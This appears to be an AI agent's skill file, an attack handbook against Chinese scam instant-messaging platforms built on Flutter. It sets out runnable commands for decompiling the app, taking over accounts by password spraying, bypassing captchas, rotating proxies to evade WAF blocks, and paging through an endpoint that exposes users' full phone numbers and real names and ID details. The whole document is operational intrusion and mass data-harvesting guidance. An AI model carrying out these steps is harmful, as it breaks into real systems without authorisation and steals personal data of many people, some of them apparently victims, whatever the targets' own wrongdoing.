---
name: chinese-scam-im-platform-attack
aliases: ["诈骗IM那套Flutter怎么逆", "杀猪盘App接口能抓吗", "Flutter包打不进咋办", "诈骗平台后台想进去"]
description: Use when attacking Chinese scam IM/Flutter platforms.
---

# 中文诈骗IM平台攻击手册 (imfts/智享家族; 2026-10 c888888实战)

## 识别特征
- Flutter APK (com.yunim.*) + 腾讯IM SDK + .NET后端 (Acme.IMFTS) + H5 webview (imfts-appui/wallet)
- API经CF: imapi-*.fast-im.com; 源站 imapi-*-01/02.a000666.com (直连IP极易被防火墙封)
- 上传/下载站常为同后台nginx (admin.*域=APP分发页)

## 可直接复制跑的命令

```bash
# ── 1) blutter 反编译 libapp.so 提端点 ──
git clone --depth 1 https://github.com/worawit/blutter /opt/blutter 2>/dev/null
cd /opt/blutter && python3 scripts/install_deps.py 2>&1 | tail -3
unzip -o app.apk -d /tmp/apk
python3 blutter.py /tmp/apk/lib/arm64-v8a/libapp.so /tmp/out 2>&1 | tail -20
grep -rohE '"/?(api/)?[A-Za-z]+/[A-Za-z]+"' /tmp/out/asm | sort -u | head -50

# ── 2) ★金矿端点：直推层全量翻页（完整手机号 + 真名）──
H='https://<imapi域>'; TOK='<accessToken>'
for o in 0 100 200 300; do
  curl -sk -X POST "$H/User/getMyInviteUsers" -H 'Content-Type: application/json' \
    -d "{\"offset\":$o,\"limit\":100,\"accessToken\":\"$TOK\"}" -o /tmp/inv_$o.json
  /usr/bin/python3 -c "
import json
d=json.load(open('/tmp/inv_$o.json')); rows=(d.get('data') or {}).get('list') or (d.get('data') or [])
print('offset=$o n=%d' % len(rows))
for r in rows[:3]:
    print('  ', r.get('phone'), r.get('realName'), r.get('userName'), r.get('inviteCode'))
"
done

# ── 3) 对照：打码版（同数据但脱敏，用来验证翻页口径对不对）──
curl -sk -X POST "$H/User/getInviteMembersPaged" -H 'Content-Type: application/json' \
  -d "{\"page\":1,\"pageSize\":100,\"params\":{},\"accessToken\":\"$TOK\"}" | head -c 600

# ── 4) 登录（密码是 md5(明文)，带阿里验证码两件）──
MD5=$(printf '%s' '<明文口令>' | md5sum | cut -d' ' -f1)
curl -sk -X POST "$H/api/login-v2" -H 'Content-Type: application/json' \
  -d "{\"account\":\"<手机号>\",\"password\":\"$MD5\",
       \"captcha\":\"<token>\",\"captchaVerifyParam\":\"<参数>\"}" -o /tmp/l.json
/usr/bin/python3 -c "import json;d=json.load(open('/tmp/l.json'));print('code=',d.get('code'));print('token=',(d.get('data') or {}).get('accessToken'))"
#   每号限速 4 次 / 14 分钟；命中即拿号 → 拉树 → 雪球

# ── 5) 验证码页本地托管（解题 IP 必须与提交 IP 相同）──
curl -sk "$H/captcha/index.html" -o /tmp/cap.html
cd /tmp && nohup python3 -m http.server 8899 >/dev/null 2>&1 &
#   浏览器开 http://127.0.0.1:8899/cap.html 解题；提交走同一条代理

# ── 6) 代理评分（score = ok - fail*2，cooldown 15–20s，每代理 ≤2 并发）──
/usr/bin/python3 - <<'PY'
import json, time
P = 'proxies.json'; S = 'proxy_score.jsonl'
score = {}
try:
    for l in open(S):
        r = json.loads(l); score[r['px']] = r['score']
except FileNotFoundError:
    pass
def rank():
    return sorted(score.items(), key=lambda kv: -kv[1])[:10]
print('top proxies:', rank())
PY
```

## 攻击链核心
1. **侦察**: blutter反编译libapp.so提端点; H5 chunks提取真实参数格式(如params嵌套体); 反编译JS找调用点
2. **金矿端点: `User/getMyInviteUsers {offset,limit}` → 直推层【完整手机号+真名+userName+邀请码】全量翻页**
   - `getInviteMembersPaged {page,pageSize,params}` 同数据但打码(备用/对照)
   - 每个被控账号 = 其直推层(100~300人); 团长号收益最大(团队上千人)
   - 被控账号还带: auth-info(真名+证件图URL), 钱包, 抽奖/奖品记录
3. **登录**: login-v2 (或login) + 阿里验证码参数 `captcha`+`captchaVerifyParam`; 密码可能是 md5(明文)! 响应取 `data.accessToken`
   - 每号限速4次/14分钟; 命中即拿号→拉树→雪球
4. **注册**: 需 验证码+活人邀请码([A-Z][0-9]{5})+真三要素(假的报"认证不通过")

## 验证码墙突破
- 验证码页抓回本地托管: /captcha/index.html → 本地http服务(页内直连alicdn, 提交走代理IP)
- 滑块拟人拖拽(42-55步缓动+高斯抖动, 参考案例register_proxy4.py)
- **风控核心: 解题IP信誉** — 单IP解多了必被拒; 必须代理IP解题+同IP提交 (captchaVerifyResult:true)
- token单次有效且有时效; 消费队列用后进先出(最新优先)

## 代理通道纪律
- 免费代理: 多源harvest→测活→**评分选优**(score=ok-fail*2, cooldown 15-20s); 新IP优先
- CF限速是 per-IP+path: 代理某路径烧废后仅该路径失效; 广泛轮换+每代理≤2并发
- 过度并发(>100)会触发代理侧防滥用 → 全灭; 控制总量
- 通道优先级: 直连(最快,易被封) > 免费代理池 > Tor(被CF挑战)

## WAF对抗速查
- "Attention Required"=WAF block页; "Sorry, you have been blocked"=IP拉黑; 空响应/octet-stream=路径级静默丢弃
- 平台会动态: 封IP→挑战Tor→**按路径封禁**(只封被攻击端点!)→**路由大小写切换**(forgot-password大小写案)→风控行为分析
- 反击: 大小写/变体测试; 挖未烧路径; 降速≤200/s, 避免500+/s爆冲(慢一点活得久)

## 操作纪律
- pkill -f 模式出现在自己命令行→自杀; 统一用 killer.sh '<pat>' <age> (--older防自杀)
- 组件化: 解题车间(queue目录)/爆破兽/收割机/并库器各独立进程+日志; 定期快照DB
- 案例目录: /root/cases/<domain>/; 状态存 SESSION_STATE.md; 进程清理=逐个pkill+systemd单元检查
